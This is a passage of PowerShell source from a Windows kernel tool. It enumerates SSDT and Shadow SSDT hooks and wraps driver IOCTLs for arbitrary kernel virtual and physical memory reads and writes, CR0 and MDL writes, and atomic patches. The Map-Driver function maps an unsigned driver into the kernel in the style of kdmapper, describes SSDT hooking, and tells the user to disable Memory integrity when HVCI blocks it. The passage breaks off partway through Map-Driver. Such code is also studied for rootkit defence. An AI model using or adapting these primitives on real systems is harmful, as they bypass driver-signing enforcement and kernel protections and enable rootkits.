        $modName = Resolve-VaToModule -VA $funcVA -Modules $moduleList

        $isHooked = ($modName -ne 'ntoskrnl.exe')

        if ($HooksOnly -and -not $isHooked) { continue }

        $results.Add([PSCustomObject]@{
            Index       = $i
            FunctionVA  = "0x{0:X16}" -f $funcVA
            Offset      = "0x{0:X}" -f $relOffset
            StackParams = $stackParams
            Module      = $modName
            Hooked      = $isHooked
        })
    }

    return $results
}
function Enum-ShadowSsdtTable {
    <#
    .SYNOPSIS
        Enumerates the Shadow SSDT (win32k service table).
    .DESCRIPTION
        Resolves KeServiceDescriptorTableShadow via PDB symbol, reads Descriptor 1
        (the Shadow/win32k table), walks all entries, decodes each using the same
        encoding as the main SSDT, and flags entries pointing outside win32k*.sys.
    .PARAMETER Handle
        Open driver handle from Get-DriverHandle.
    .PARAMETER MaxEntries
        Maximum number of entries to walk. Default 768 (Shadow SSDT is typically larger).
    .PARAMETER HooksOnly
        Only return entries that point outside win32k*.sys.
    .EXAMPLE
        Enum-ShadowSsdtTable -Handle $handle
        Enum-ShadowSsdtTable -Handle $handle -HooksOnly
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [int]$MaxEntries = 768,
        [switch]$HooksOnly
    )

    Assert-KernelHandle $Handle

    # --- Resolve ntoskrnl base ---
    $ntInfo     = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
    $KernelBase = [Int64]$ntInfo.ImageBase

    if ($KernelBase -eq 0) {
        throw "Failed to retrieve ntoskrnl base address."
    }

    # --- Resolve KeServiceDescriptorTableShadow via PDB ---
    $RVA = Resolve-SymbolRva -FunctionName KeServiceDescriptorTableShadow
    if ($null -eq $RVA -or $RVA -le 0) {
        throw "PDB symbol 'KeServiceDescriptorTableShadow' not found."
    }

    $TableAddress = $KernelBase + $RVA

    # --- Descriptor 1 = Shadow Table (win32k) ---
    # Each descriptor is 0x20 bytes (32 decimal)
    # Descriptor 0 = System Service Table (ntoskrnl) @ offset 0x00
    # Descriptor 1 = Shadow Table (win32k)            @ offset 0x20
    $ShadowDescriptor = $TableAddress + 0x20

    # --- Read Shadow table base pointer ---
    $ShadowTableBase = Read-KernelInt64Safe -Handle $Handle -VA $ShadowDescriptor
    if ($ShadowTableBase -eq 0) {
        throw "Shadow SSDT base is NULL - win32k may not be mapped (need a GUI session / csrss context)."
    }

    # --- Read entry count (offset +0x10 within the descriptor) ---
    $countBytes = Read-KernelSafe -Handle $Handle -VA ($ShadowDescriptor + 0x10) -Size 4
    $EntryCount = if ($null -ne $countBytes) {
        [BitConverter]::ToInt32($countBytes, 0)
    } else { $MaxEntries }

    $EntryCount = [Math]::Min($EntryCount, $MaxEntries)

    Write-Verbose ("Shadow SSDT Base: 0x{0:X16}  Entries: {1}" -f $ShadowTableBase, $EntryCount)

    # --- Build module list for VA->module resolution ---
    $moduleList = Get-KernelModuleList -Handle $Handle

    # --- Read all entries in one block ---
    $blockSize  = $EntryCount * 4
    $blockBytes = Read-KernelSafe -Handle $Handle -VA $ShadowTableBase -Size $blockSize

    if ($null -eq $blockBytes) {
        throw "Failed to read Shadow SSDT entries at 0x$("{0:X}" -f $ShadowTableBase)"
    }

    $results = [System.Collections.Generic.List[PSCustomObject]]::new($EntryCount)

    for ($i = 0; $i -lt $EntryCount; $i++) {
        $encoded = [BitConverter]::ToInt32($blockBytes, $i * 4)

        # Decode: upper 28 bits = signed relative offset, low 4 bits = stack param count
        $relOffset   = $encoded -shr 4
        $stackParams = $encoded -band 0xF

        # Absolute VA = ShadowTableBase + relOffset
        $funcVA  = $ShadowTableBase + $relOffset
        $modName = Resolve-VaToModule -VA $funcVA -Modules $moduleList

        # Shadow SSDT entries normally point to win32k.sys, win32kfull.sys, or win32kbase.sys
        $isHooked = ($modName -notlike 'win32k*')

        if ($HooksOnly -and -not $isHooked) { continue }

        $results.Add([PSCustomObject]@{
            Index       = $i
            FunctionVA  = "0x{0:X16}" -f $funcVA
            Offset      = "0x{0:X}" -f $relOffset
            StackParams = $stackParams
            Module      = $modName
            Hooked      = $isHooked
        })
    }

    return $results
}
function Resolve-SsdtTable {
    <#
    .SYNOPSIS
        One-call SSDT / Shadow SSDT enumeration with function names resolved.
    .DESCRIPTION
        Wraps Get-SyscallMap + Enum-SsdtTable / Enum-ShadowSsdtTable + name merge.
        RVA and Sub are resolved per-module from the PE file on disk.
    .PARAMETER Handle
        Open driver handle from Get-DriverHandle.
    .PARAMETER Table
        Which table to enumerate: 'SSDT' (default) or 'Shadow'.
    .PARAMETER HooksOnly
        Only return hooked entries.
    .EXAMPLE
        Resolve-SsdtTable -Handle $hFile
    .EXAMPLE
        Resolve-SsdtTable -Handle $hFile -Table Shadow
    .EXAMPLE
        Resolve-SsdtTable -Handle $hFile -HooksOnly
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [ValidateSet('SSDT','Shadow')][string]$Table = 'SSDT',
        [switch]$HooksOnly
    )

    $isShadow = ($Table -eq 'Shadow')

    # Build name map from disk
    $map = Get-SyscallMap -Shadow:$isShadow

    # Enumerate kernel table
    $entries = if ($isShadow) {
        Enum-ShadowSsdtTable -Handle $Handle -HooksOnly:$HooksOnly
    } else {
        Enum-SsdtTable -Handle $Handle -HooksOnly:$HooksOnly
    }

    # Cache: module name - { RuntimeBase, PEImageBase }
    $modCache = @{}

    foreach ($e in $entries) {
        $mod = $e.Module

        if (-not $modCache.ContainsKey($mod)) {
            # Runtime base from kernel module list
            $modInfo     = Get-KernelModuleInfo -Handle $Handle -ModuleName $mod
            $runtimeBase = [Int64]$modInfo.ImageBase

            # PE ImageBase from file on disk
            $modPath = Join-Path $env:windir "System32\drivers\$mod"
            if (-not (Test-Path $modPath)) {
                $modPath = Join-Path $env:windir "System32\$mod"
            }

            $peImageBase = [Int64]0x140000000  # fallback
            if (Test-Path $modPath) {
                $bytes  = [System.IO.File]::ReadAllBytes($modPath)
                $pin    = [GCHandle]::Alloc($bytes, 'Pinned')
                try {
                    $base   = $pin.AddrOfPinnedObject()
                    $dos    = [Marshal]::PtrToStructure($base, [Type][PE+_IMAGE_DOS_HEADER])
                    $pNt    = [IntPtr]($base.ToInt64() + $dos.e_lfanew)
                    $nt32   = [Marshal]::PtrToStructure($pNt, [Type][PE+_IMAGE_NT_HEADERS32])
                    if ($nt32.FileHeader.Machine.ToString() -eq 'AMD64') {
                        $nt64 = [Marshal]::PtrToStructure($pNt, [Type][PE+_IMAGE_NT_HEADERS64])
                        $peImageBase = [BitConverter]::ToInt64([BitConverter]::GetBytes([UInt64]$nt64.OptionalHeader.ImageBase), 0)
                    } else {
                        $peImageBase = [Int64]$nt32.OptionalHeader.ImageBase
                    }
                } finally { $pin.Free() }
            }

            $modCache[$mod] = @{ RuntimeBase = $runtimeBase; PEBase = $peImageBase }
        }

        $mc  = $modCache[$mod]
        $rva = [Int64]$e.FunctionVA - $mc.RuntimeBase

        $name = if ($map.ContainsKey([int]$e.Index)) {
            $map[[int]$e.Index]
        } else {
            try   { (Resolve-SymbolName -Rva $rva).Name }
            catch { 'Sub_{0:X}' -f ($peImageBase + $rva) }
        }
        $pdb = try {
          if ($name.StartsWith('Sub_')) {
            throw
          }
          '0x{0:X}' -f (Resolve-SymbolRva -BinaryPath "C:\Windows\System32\$mod" -FunctionName $name)
        } catch { '' }

        [PSCustomObject][Ordered]@{
            Index       = $e.Index
            RVA         = '0x{0:X}' -f $rva
            PDB         = $pdb
            FunctionVA  = $e.FunctionVA
            FileOffset  = $e.Offset
            StackParams = $e.StackParams
            Module      = $mod
            Hooked      = $e.Hooked
            Name        = $name
            Base        = '0x{0:X}' -f $peImageBase
            Sub         = '{0:X}' -f ($mc.PEBase + $rva)
        }
    }
}
#endregion
#region Read & Write
# IOCTL_READ_AND_ALLOC_VA (0x801 -> 0x222004) | Size: 24 bytes
function Read-KernelVaToUserAlloc {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$TargetVA,
        [Int64]$Size = 64,
        [switch]$HexView,
        [switch]$AutoFree
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24 -TypeSize ([Int64], [Int64], [Int64]) -Values ($TargetVA, $Size, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222004 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24
        $allocPtr = [Marshal]::ReadIntPtr($inOutPtr, 16)

        if ($allocPtr -ne [IntPtr]::Zero -and $HexView) {
            Format-HexView -Address $allocPtr -Size $Size -Mode 16x
        }
        if ($allocPtr -ne [IntPtr]::Zero -and $AutoFree) {
            Release-IntPtr $allocPtr -Method Auto
            $allocPtr = [IntPtr]::Zero
        }

        [PSCustomObject]@{
            TargetVA         = $TargetVA
            Size             = $Size
            AllocatedUserPtr = $allocPtr
            Status           = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_WRITE_KERNEL_VA (0x802 -> 0x222008) | Size: 24 bytes
function Write-KernelVaMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$TargetVA,
        [Parameter(Mandatory)][Byte[]]$Bytes
    )
    Assert-KernelHandle $Handle
    if ($Bytes.Length -eq 0) { throw "Bytes array cannot be empty." }

    $srcBufPtr = Set-IntPtr -Size $Bytes.Length
    $inOutPtr  = Set-IntPtr -Size 24 -TypeSize ([Int64], [Int64], [Int64]) -Values (
        $TargetVA,
        [Int64]$srcBufPtr.ToInt64(),
        [Int64]$Bytes.Length
    )
    try {
        [Marshal]::Copy($Bytes, 0, $srcBufPtr, $Bytes.Length)
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222008 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 0

        [PSCustomObject]@{
            TargetVA     = $TargetVA
            BytesWritten = $Bytes.Length
            Status       = $status
        }
    }
    finally {
        Release-IntPtr $srcBufPtr -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_READ_PHYSICAL_MEM (0x812 -> 0x222048) | Size: 40 bytes
function Read-PhysicalMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Int64]$Offset = 0,
        [Int64]$Size = 64,
        [ValidateSet('NonCached', 'Cached', 'WriteCombined')][string]$CacheType = 'NonCached',
        [bool]$UseMmCopyMemory = $true,
        [switch]$HexView
    )
    Assert-KernelHandle $Handle
    if ($Size -le 0) { throw "Size must be greater than 0." }
    if ($PhysicalAddress -lt 0) { throw "PhysicalAddress cannot be negative." }
    if ($Offset -lt 0) { throw "Offset cannot be negative." }

    $effectivePA = $PhysicalAddress + $Offset

    $cacheId = switch ($CacheType) {
        'NonCached'     { 0 }
        'Cached'        { 1 }
        'WriteCombined' { 2 }
    }

    $recvBuf  = Set-IntPtr -Size $Size
    $inOutPtr = Set-IntPtr -Size 40
    try {
        [Marshal]::WriteInt64($inOutPtr, 0,  $effectivePA)
        [Marshal]::WriteInt64($inOutPtr, 8,  [Int64]$recvBuf.ToInt64())
        [Marshal]::WriteInt64($inOutPtr, 16, $Size)
        [Marshal]::WriteInt32($inOutPtr, 24, $cacheId)
        [Marshal]::WriteInt32($inOutPtr, 28, $(if ($UseMmCopyMemory) { 1 } else { 0 }))
        [Marshal]::WriteInt64($inOutPtr, 32, 0)

        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222048 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesRead = [Int64][Marshal]::ReadInt64($inOutPtr, 32)
        $copied    = @()

        if ($bytesRead -gt 0) {
            $len = [Int32][Math]::Min($bytesRead, $Size)
            $copied = New-Object Byte[] $len
            [Marshal]::Copy($recvBuf, $copied, 0, $len)
            if ($HexView) {
                Format-HexView -Address $recvBuf -Size $len -Mode 16x
            }
        }

        [PSCustomObject]@{
            PhysicalAddress  = $PhysicalAddress
            Offset           = $Offset
            EffectivePA      = $effectivePA
            BytesTransferred = $bytesRead
            Bytes            = $copied
            Status           = $status
        }
    }
    finally {
        Release-IntPtr $recvBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_WRITE_PHYSICAL_MEM (0x813 -> 0x22204C) | Size: 40 bytes
function Write-PhysicalMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Parameter(Mandatory)][Byte[]]$Bytes,
        [ValidateSet('NonCached', 'Cached', 'WriteCombined')][string]$CacheType = 'NonCached'
    )
    Assert-KernelHandle $Handle
    if ($Bytes.Length -eq 0) { throw "Bytes array cannot be empty." }

    $cacheId = switch ($CacheType) {
        'NonCached'     { 0 }
        'Cached'        { 1 }
        'WriteCombined' { 2 }
    }

    $srcBuf   = Set-IntPtr -Size $Bytes.Length
    $inOutPtr = Set-IntPtr -Size 40
    try {
        [Marshal]::Copy($Bytes, 0, $srcBuf, $Bytes.Length)

        [Marshal]::WriteInt64($inOutPtr, 0,  $PhysicalAddress)
        [Marshal]::WriteInt64($inOutPtr, 8,  [Int64]$srcBuf.ToInt64())
        [Marshal]::WriteInt64($inOutPtr, 16, [Int64]$Bytes.Length)
        [Marshal]::WriteInt32($inOutPtr, 24, $cacheId)
        [Marshal]::WriteInt32($inOutPtr, 28, 0)
        [Marshal]::WriteInt64($inOutPtr, 32, 0)

        $status       = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22204C -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesWritten = [Int64][Marshal]::ReadInt64($inOutPtr, 32)

        [PSCustomObject]@{
            PhysicalAddress  = $PhysicalAddress
            BytesTransferred = $bytesWritten
            CacheType        = $CacheType
            Status           = $status
        }
    }
    finally {
        Release-IntPtr $srcBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_CR0_WRITE          (0x81E -> 0x222078) | Size: 24 bytes
function Write-KernelViaCr0 {
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,
        [Parameter(Mandatory)]
        [Int64]$TargetVA,
        [Parameter(Mandatory)]
        [byte[]]$Bytes,
        [switch]$Force
    )
    Assert-KernelHandle $Handle

    if ($Bytes.Length -eq 0) { throw "Empty buffer." }

    # 64 KB cap matches driver-side CR0_WRITE_MAX_SIZE
    if ($Bytes.Length -gt 0x10000) {
        throw "Size $($Bytes.Length) exceeds 64 KB maximum for CR0 write."
    }

    # Client-side hypervisor check: catch early with a friendly error
    # instead of getting STATUS_NOT_SUPPORTED from the driver
    $cpuid = Invoke-Cpuid -Handle $Handle -FunctionId 1

    if ($cpuid -and ($cpuid.ECX -band (1 -shl 31))) {
        Write-Warning ("Hypervisor detected (CPUID.1 ECX.31). " +
		   "CR0 write will proceed - driver checks HVCI status. " +
		   "If HVCI is enforced, driver returns STATUS_NOT_SUPPORTED (0xC00000BB). " +
		   "Use -Force to suppress this warning.")
    }

    $ioctl  = [UInt32]((0x22 -shl 16) -bor (0x81E -shl 2))
    $header = 16                          # TargetVA(8) + Size(4) + Reserved(4)
    $total  = $header + $Bytes.Length
    $ptr    = Set-IntPtr -Size $total

    try {
        [Marshal]::WriteInt64($ptr, 0, [Int64]$TargetVA)
        [Marshal]::WriteInt32($ptr, 8, $Bytes.Length)
        [Marshal]::WriteInt32($ptr, 12, 0)
        [Marshal]::Copy($Bytes, 0, [IntPtr]($ptr.ToInt64() + $header), $Bytes.Length)

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle `
            -IoCtrlCode $ioctl -InOutPtr $ptr `
            -InputSize $total -OutputSize 0

        [PSCustomObject]@{
            TargetVA    = '0x{0:X16}' -f ([Int64]$TargetVA)
            Size        = $Bytes.Length
            PteModified = $false
            Status      = $status
        }
    }
    finally {
        if ($ptr -ne [IntPtr]::Zero) { 
            [Marshal]::FreeHGlobal($ptr) 
        }
    }
}

# Write-KernelViaMdl  IOCTL_MDL_WRITE (0x81F)
function Write-KernelViaMdl {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr] $Handle,
        [Parameter(Mandatory)]
        [Int64] $TargetVA,
        [Parameter(Mandatory)]
        [byte[]] $Data
    )

    if ($Data.Length -eq 0) {
        Write-Warning "Write-KernelViaMdl: empty data."
        return $null
    }
    if ($Data.Length -gt 65536) {
        Write-Warning "Write-KernelViaMdl: data exceeds 64 KB limit."
        return $null
    }

    # Header: TargetVA(8) + Size(4) + Reserved(4) = 16 bytes
    $headerSize = 16
    $totalSize  = $headerSize + $Data.Length
    $ioctl      = [UInt32]((0x22 -shl 16) -bor (0x81F -shl 2))

    $buf = [Marshal]::AllocHGlobal($totalSize)
    try {
        [Marshal]::WriteInt64($buf, 0, [Int64]$TargetVA)
        [Marshal]::WriteInt32($buf, 8, $Data.Length)
        [Marshal]::WriteInt32($buf, 12, 0)   # Reserved

        # Copy payload after header
        [Marshal]::Copy($Data, 0, [IntPtr]($buf.ToInt64() + $headerSize), $Data.Length)

        $ret = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode $ioctl -InOutPtr $buf -InputSize $totalSize -OutputSize 0
        return $ret
    }
    finally {
        [Marshal]::FreeHGlobal($buf)
    }
}

# Write-KernelViaMdlProtect IOCTL_MDL_PROTECT_WRITE (0x821)
function Write-KernelViaMdlProtect {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr] $Handle,
        [Parameter(Mandatory)]
        [Int64] $TargetVA,
        [Parameter(Mandatory)]
        [byte[]] $Data
    )

    if ($Data.Length -eq 0) {
        Write-Warning "Write-KernelViaMdlProtect: empty data."
        return $null
    }
    if ($Data.Length -gt 65536) {
        Write-Warning "Write-KernelViaMdlProtect: data exceeds 64 KB limit."
        return $null
    }

    # Header: TargetVA(8) + Size(4) + Reserved(4) = 16 bytes  (MDL_WRITE_REQUEST)
    $headerSize = 16
    $totalSize  = $headerSize + $Data.Length
    $ioctl      = [UInt32]((0x22 -shl 16) -bor (0x821 -shl 2))

    $buf = [Marshal]::AllocHGlobal($totalSize)
    try {
        [Marshal]::WriteInt64($buf, 0, [Int64]$TargetVA)
        [Marshal]::WriteInt32($buf, 8, $Data.Length)
        [Marshal]::WriteInt32($buf, 12, 0)   # Reserved

        [Marshal]::Copy($Data, 0, [IntPtr]($buf.ToInt64() + $headerSize), $Data.Length)

        $ret = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode $ioctl -InOutPtr $buf -InputSize $totalSize -OutputSize 0
        return $ret
    }
    finally {
        [Marshal]::FreeHGlobal($buf)
    }
}

# Invoke-AtomicPatch IOCTL_ATOMIC_PATCH (0x820)
function Invoke-AtomicPatch {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][IntPtr]  $Handle,
        [Parameter(Mandatory)][UInt64]  $TargetVA,
        [Parameter(Mandatory)][Int64]   $Expected,
        [Parameter(Mandatory)][Int64]   $New
    )

    # ATOMIC_PATCH_REQUEST: TargetVA(8) + ExpectedValue(8) + NewValue(8) + PreviousValue(8) = 32 bytes
    $size  = 32
    $buf   = [Marshal]::AllocHGlobal($size)
    $ioctl = [UInt32]((0x22 -shl 16) -bor (0x820 -shl 2))

    try {
        [Marshal]::WriteInt64($buf, 0,  [Int64]$TargetVA)
        [Marshal]::WriteInt64($buf, 8,  $Expected)
        [Marshal]::WriteInt64($buf, 16, $New)
        [Marshal]::WriteInt64($buf, 24, 0)  # PreviousValue (output)

        $ret = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode $ioctl -InOutPtr $buf -InputSize $size -OutputSize $size

        $prev = [Marshal]::ReadInt64($buf, 24)

        return [PSCustomObject]@{
            Success       = ($prev -eq $Expected)
            PreviousValue = $prev
            NtStatus      = $ret
        }
    }
    finally {
        [Marshal]::FreeHGlobal($buf)
    }
}
#endregion
#region Driver
function Map-Driver {
<#
.SYNOPSIS
    Maps an unsigned driver into kernel via PPLcontrol primitives (V3 method).
    based on origional idea from kdmapper.cpp & use modern logic 
    Like, ssdt hooking, etc

.DESCRIPTION
    Optimized for minimal kernel round-trips with full crash logging.

    PHASE 1  Parse PE + build mapped image locally       (0 kernel calls)
    PHASE 2  ExAllocatePoolWithTag                       (1 SSDT)
    PHASE 3  Apply relocations on local buffer           (0 kernel calls)
    PHASE 4  Resolve imports + patch IAT locally         (N SSDT, 1 per import)
    PHASE 5  Write image to kernel in 4K pages           (ceil(ImageSize/4K) Writes)
    PHASE 6  Create DRIVER_OBJECT + init as byte[]       (3 SSDT + 1 Read + 1 Write)
    PHASE 7  Call DriverEntry                            (1 SSDT)

    Total:   7 + N + ceil(ImageSize/0x1000) kernel calls

    Logs every step to screen (Write-Host) and to a file on the Desktop.
    If anything crashes/throws, the log shows exactly which phase and
    what values were in play at the time.

.PARAMETER DriverPath
    Path to the .sys file to map.

.PARAMETER LogPath
    Log file path. Default: Desktop\MapDriver.log
#>
    [CmdletBinding()]
    param (
        [Parameter(Mandatory = $true)]
        [IntPtr]$handle,

        [Parameter(Mandatory = $true)]
        [string]$DriverPath,

        [string]$DriverName   = "MappedDriver",
        [string]$RegistryPath = "\Registry\Machine\System\CurrentControlSet\Services\Fake",

        [string]$DeviceName,                # e.g. "AdvCare opens handle after mapping
        [string]$DevicePrefix = '??',       # namespace prefix: '??' (default) or 'Device'

        [int]$ChunkSize = 0x400,            # shield.sys packet is 0x450, data at 0x50 max 0x400 (1KB)

        [string]$LogPath = (Join-Path ([System.IO.Path]::GetTempPath()) 'MapDriver.log')
    )

function Read-KernelInt64([Int64]$VA) {
    $r = Read-KernelVaToUserAlloc -Handle $handle -TargetVA $VA -Size 8
    try {
        if (-not $r.Status.Success -or $r.AllocatedUserPtr -eq [IntPtr]::Zero) { return 0L }
        return [Int64][Marshal]::ReadInt64($r.AllocatedUserPtr, 0)
    } finally {
        if ($r.AllocatedUserPtr -ne [IntPtr]::Zero) { Release-IntPtr $r.AllocatedUserPtr -Method NtHandle }
    }
}
function Read-KernelInt32([Int64]$VA) {
    $r = Read-KernelVaToUserAlloc -Handle $handle -TargetVA $VA -Size 4
    try {
        if (-not $r.Status.Success -or $r.AllocatedUserPtr -eq [IntPtr]::Zero) { return 0 }
        return [Int32][Marshal]::ReadInt32($r.AllocatedUserPtr, 0)
    } finally {
        if ($r.AllocatedUserPtr -ne [IntPtr]::Zero) { Release-IntPtr $r.AllocatedUserPtr -Method NtHandle }
    }
}

    $ImageBase = Get-KernelModuleInfo -Handle $handle -ModuleName 'ntoskrnl.exe' | select -ExpandProperty ImageBase

    $osBuild = [int](Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion" -ErrorAction Stop).CurrentBuild
    if ($osBuild -ge 22000) {
        $hypervisorActive = [bool](Get-CimInstance -ClassName Win32_ComputerSystem -ErrorAction Stop).HypervisorPresent
        $dg = Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard -ErrorAction Stop
        $hvciActive = (@($dg.SecurityServicesRunning) -contains 2)
        if ($hypervisorActive -and $hvciActive) {
            throw "Hypervisor / HVCI is active (HypervisorPresent=$hypervisorActive, HVCIActive=$hvciActive). Disable Memory integrity and reboot."
        }
    }

    $Marshal = [Marshal]

    # ================================================================
    #  Logging helper -- writes to screen AND appends to log file
    # ================================================================

    $Script:LogFile = $LogPath

    function Log {
        param([string]$Msg, [string]$Level = 'INFO')
        $ts   = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
        $line = "[{0}] [{1}] {2}" -f $ts, $Level, $Msg
        switch ($Level) {
            'ERROR' { Write-Host $line -ForegroundColor Red }
            'WARN'  { Write-Host $line -ForegroundColor Yellow }
            'OK'    { Write-Host $line -ForegroundColor Green }
            default { Write-Host $line -ForegroundColor Cyan }
        }
        [System.IO.File]::AppendAllText($Script:LogFile, "$line`r`n", [System.Text.UTF8Encoding]::new($false))
    }

    # ================================================================
    #  Chunked kernel writer
    # ================================================================

    function Write-KernelChunked {
        param (
            [Int64]$BaseVA,
            [byte[]]$Data,
            [int]$PageSize
        )
        $Offset = 0
        $Total  = $Data.Length
        while ($Offset -lt $Total) {
            $Len   = [Math]::Min($PageSize, $Total - $Offset)
            $Chunk = New-Object byte[] $Len
            [Array]::Copy($Data, $Offset, $Chunk, 0, $Len)
            Write-KernelVaMemory -Handle $handle -TargetVA ([Int64]($BaseVA + $Offset)) -Bytes $Chunk
            $Offset += $Len
        }
    }

    # ================================================================
    #  Start
    # ================================================================

    Log "============================================"
    Log "Invoke-MapDriver starting"
    Log ("  Driver   : {0}" -f $DriverPath)
    Log ("  Name     : \Driver\{0}" -f $DriverName)
    Log ("  Registry : {0}" -f $RegistryPath)
    Log ("  ChunkSize: 0x{0:X}" -f $ChunkSize)
    Log ("  Log file : {0}" -f $LogPath)
    Log "============================================"

    if (-not (Test-Path $DriverPath)) {
        Log "Driver file not found: $DriverPath" 'ERROR'
        throw "File not found: $DriverPath"
    }

    $RawBytes = [System.IO.File]::ReadAllBytes($DriverPath)
    $Pin = [GCHandle]::Alloc($RawBytes, 'Pinned')
    $RawBase = $Pin.AddrOfPinnedObject()

    # Track state for crash diagnostics
    $State = [ordered]@{
        Phase         = 'INIT'
        PoolBase      = 0
        DrvObjVA      = 0
        ImageSize     = 0
        EntryVA       = 0
        LastImport    = ''
        RelocCount    = 0
        ImportCount   = 0
        ChunksWritten = 0
    }

    try {
        # ==============================================================
        # PHASE 1 -- Parse PE + build full mapped image (0 kernel calls)
        # ==============================================================

        $State.Phase = 'PHASE1_PARSE_PE'
        Log "PHASE 1: Parsing PE headers..."

        $DOS = $Marshal::PtrToStructure($RawBase, [Type][PE+_IMAGE_DOS_HEADER])

        if ($DOS.e_magic -ne 0x5A4D) {
            Log ("Invalid DOS magic: 0x{0:X} (expected 0x5A4D)" -f $DOS.e_magic) 'ERROR'
            throw "Not a valid PE file"
        }

        $NT = $Marshal::PtrToStructure(
            [IntPtr]($RawBase.ToInt64() + $DOS.e_lfanew),
            [Type][PE+_IMAGE_NT_HEADERS64]
        )

        if ($NT.Signature -ne 0x4550) {
            Log ("Invalid PE signature: 0x{0:X}" -f $NT.Signature) 'ERROR'
            throw "Invalid PE signature"
        }

        if ($NT.FileHeader.Machine -ne 0x8664) {
            Log ("Not x64: Machine=0x{0:X}" -f $NT.FileHeader.Machine) 'ERROR'
            throw "Only x64 drivers supported"
        }

        # Cast all PE fields to [Int64] PE headers use UInt32/UInt64 which
        # cause PowerShell to promote arithmetic to Double, breaking :X format
        $ImageSize   = [Int64]$NT.OptionalHeader.SizeOfImage
        $HeaderSize  = [Int64]$NT.OptionalHeader.SizeOfHeaders
        $EntryRVA    = [Int64]$NT.OptionalHeader.AddressOfEntryPoint
        $OrigBase    = [Int64]$NT.OptionalHeader.ImageBase
        $NumSections = [Int32]$NT.FileHeader.NumberOfSections
        $KernelBase  = [Int64]$ImageBase

        $State.ImageSize = $ImageSize

        Log ("  ImageSize    = 0x{0:X} ({1} KB)" -f $ImageSize, [Math]::Round($ImageSize/1024))
        Log ("  EntryRVA     = 0x{0:X}" -f $EntryRVA)
        Log ("  ImageBase    = 0x{0:X}" -f $OrigBase)
        Log ("  Sections     = {0}" -f $NumSections)
        Log ("  KernelBase   = 0x{0:X}" -f $KernelBase)

        # Build local mapped image
        $Image = New-Object byte[] $ImageSize
        $Marshal::Copy($RawBase, $Image, 0, $HeaderSize)

        $SecPtr  = [IntPtr]($RawBase.ToInt64() + $DOS.e_lfanew + $Marshal::SizeOf([Type][PE+_IMAGE_NT_HEADERS64]))
        $SecSize = $Marshal::SizeOf([Type][PE+_IMAGE_SECTION_HEADER])

        for ($s = 0; $s -lt $NumSections; $s++) {
            $Sec = $Marshal::PtrToStructure(
                [IntPtr]($SecPtr.ToInt64() + ($s * $SecSize)),
                [Type][PE+_IMAGE_SECTION_HEADER]
            )
            if ($Sec.SizeOfRawData -eq 0) {
                Log ("  Section {0}: empty (VirtSize=0x{1:X}), skipped" -f $s, $Sec.VirtualSize)
                continue
            }
            $Len = [Math]::Min($Sec.SizeOfRawData, $Sec.VirtualSize)
            $Marshal::Copy(
                [IntPtr]($RawBase.ToInt64() + $Sec.PointerToRawData),
                $Image, $Sec.VirtualAddress, $Len
            )
            Log ("  Section {0}: VA=0x{1:X} Raw=0x{2:X} Size=0x{3:X}" -f $s, $Sec.VirtualAddress, $Sec.PointerToRawData, $Len)
        }

        Log "PHASE 1 complete" 'OK'

        # ==============================================================
        # PHASE 2 -- Allocate kernel pool (1 SSDT call)
        # ==============================================================

        $State.Phase = 'PHASE2_POOL_ALLOC'
        $osBuild = [int](Get-CimInstance Win32_OperatingSystem).BuildNumber
        Log "PHASE 2: Allocating kernel pool (Build $osBuild)..."

        if ($osBuild -ge 22000) {
            # Win11/HVCI: MmAllocateIndependentPages allocates from PFN database
            # Pages start WRITABLE. After image write, we flip to EXECUTABLE
            # via MmSetPageProtection (Phase 5.5). Both are unexported PDB resolve.
            $AllocRVA = Resolve-SymbolRva -FunctionName MmAllocateIndependentPages
            $AllocVA  = [Int64]($KernelBase + $AllocRVA)
            Log ("  MmAllocateIndependentPages at 0x{0:X}" -f $AllocVA)

            # MmAllocateIndependentPages(SIZE_T NumberOfBytes, ULONG Node)
            $PoolBase = Invoke-KernelFunctionAtVa -Handle $handle -FunctionVA $AllocVA -Args @([Int64]$ImageSize, 0L) | select -ExpandProperty ReturnValue
            Log ("  Used MmAllocateIndependentPages (PFN direct, writable)") 'OK'
        } else {
            # Win10: NonPagedPool (0) is already RWX, no HVCI
